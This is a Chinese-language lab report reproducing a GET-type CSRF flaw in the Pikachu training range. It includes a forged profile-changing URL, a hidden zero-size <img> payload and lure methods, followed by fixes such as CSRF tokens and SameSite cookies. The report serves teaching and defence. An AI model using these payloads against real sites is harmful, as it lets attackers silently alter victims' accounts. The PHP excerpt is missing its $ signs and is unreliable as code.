# Pikachu CSRF (GET) 漏洞复现报告

## 1. 漏洞概述

| 项目 | 说明 |
| --- | --- |
| 漏洞类型 | 跨站请求伪造（CSRF）—— GET 类型 |
| 风险等级 | 中危（可导致受害者以当前身份执行非自愿操作，如修改个人信息、转账等） |
| 影响范围 | 使用 GET 请求执行敏感操作且未添加 CSRF Token 或 Referer 校验的 Web 应用 |

## 2. 环境说明

- **靶机**：Windows 10 + phpStudy（Apache 2.4 + PHP 5.2.17）
- **靶场**：Pikachu（`vul/csrf/csrfget.php`）
- **攻击机**：本机（浏览器）或另一台机器（用于构造恶意页面）
- **辅助工具**：Burp Suite（用于抓包分析）、浏览器开发者工具

## 3. 漏洞原理分析

`csrfget.php` 的核心逻辑如下（简化）：

```
// 接收 GET 参数
sex =_GET['sex'];
phonenum =_GET['phonenum'];
add =_GET['add'];
email =_GET['email'];
// 直接更新数据库，无任何 CSRF 防护
update_sql = "UPDATE member SET sex='sex', phonenum='phonenum', address='add', email='$email' WHERE id=1";
mysqli_query(conn,update_sql);
```

- 所有修改个人信息的操作都通过 **GET 请求** 完成，参数直接在 URL 中传递。
- 后端没有校验请求来源（无 Referer 检查、无 CSRF Token）。
- 攻击者只需诱导受害者点击一个精心构造的链接或访问一个恶意页面，即可在受害者不知情的情况下修改其个人信息。

## 4. 复现步骤

### 4.1 登录靶场并查看正常操作

1. 访问 Pikachu 首页，使用默认账号 `admin` / `admin` 登录（或注册一个新用户）。
2. 进入 **CSRF → CSRF(GET)** 页面。
3. 填写表单（如性别、电话、地址、邮箱），点击「提交」，观察 URL 变化：

```
http://127.0.0.1/pikachu/vul/csrf/csrfget.php?sex=男&phonenum=13800138000&add=北京&email=test@test.com&submit=submit
```

数据成功修改，页面提示“信息修改成功”。

### 4.2 构造恶意链接

将上述 URL 中的参数值替换为攻击者想要的值，例如：

```
http://127.0.0.1/pikachu/vul/csrf/csrfget.php?sex=女&phonenum=110&add=黑客地址&email=hacker@evil.com&submit=submit
```

### 4.3 诱导受害者点击

- **方法一**：直接发送该链接给受害者（如通过聊天软件、邮件），诱骗其点击。
- **方法二**：将链接隐藏在 `<img>` 标签中，受害者浏览恶意页面时自动发出 GET 请求：

```
<img src="http://127.0.0.1/pikachu/vul/csrf/csrfget.php?sex=女&phonenum=110&add=地址&email=hacker@evil.com&submit=submit" width="0" height="0">
```

### 4.4 验证攻击效果

受害者点击链接或加载恶意页面后，再次查看其个人信息，发现已被篡改为攻击者设定的内容。攻击成功。

## 5. 风险分析

- 攻击者无需窃取用户密码，仅需诱导用户点击一个链接即可执行敏感操作。
- 如果此类漏洞出现在修改密码、转账、删除资源等高风险接口，可能导致账户被盗或财产损失。
- 由于 GET 请求可以被 `<img>`、`<script>`、`<link>` 等标签自动触发，攻击面非常广。

## 6. 修复建议

- **使用 POST 请求**：将敏感操作改为 POST 请求，并配合 CSRF Token 校验。
- **添加 CSRF Token**：每次表单生成时附带随机 Token，提交时校验。
- **Referer 校验**：检查请求头的 Referer 字段是否来自本站（可被绕过，作为辅助手段）。
- **SameSite Cookie 属性**：将 Session Cookie 的 SameSite 属性设为 `Strict` 或 `Lax`，限制跨站携带 Cookie。
- **重要操作二次确认**：如修改密码、转账等，要求输入原密码或验证码。

## 7. 排错记录

| 现象 | 原因 | 解决方法 |
|------|------|----------|
| 点击恶意链接后页面空白 | 参数编码问题（如中文未 URL 编码） | 使用 Burp 或浏览器工具对参数进行 URL 编码 |
| `<img>` 标签未触发请求 | 浏览器安全策略阻止（如 CSP） | 使用 `<a>` 标签并诱导点击，或检查 CSP 头 |
| 修改不成功，提示未登录 | 受害者未在靶场保持登录状态 | 确保受害者先登录靶场，再触发 CSRF |
| 参数中包含特殊字符导致 SQL 报错 | 未做输入过滤，SQL 语句出错 | 属于 SQL 注入问题，不影响 CSRF 演示 |

## 8. 参考资料

- Pikachu 源码：`vul/csrf/csrfget.php`
- [OWASP Cross-Site Request Forgery (CSRF)](https://owasp.org/www-community/attacks/csrf)
- [SameSite Cookie 详解](https://developer.mozilla.org/zh-CN/docs/Web/HTTP/Headers/Set-Cookie/SameSite)
- [Pikachu 靶场官方仓库](https://github.com/zhuifengshaonianhanlu/pikachu)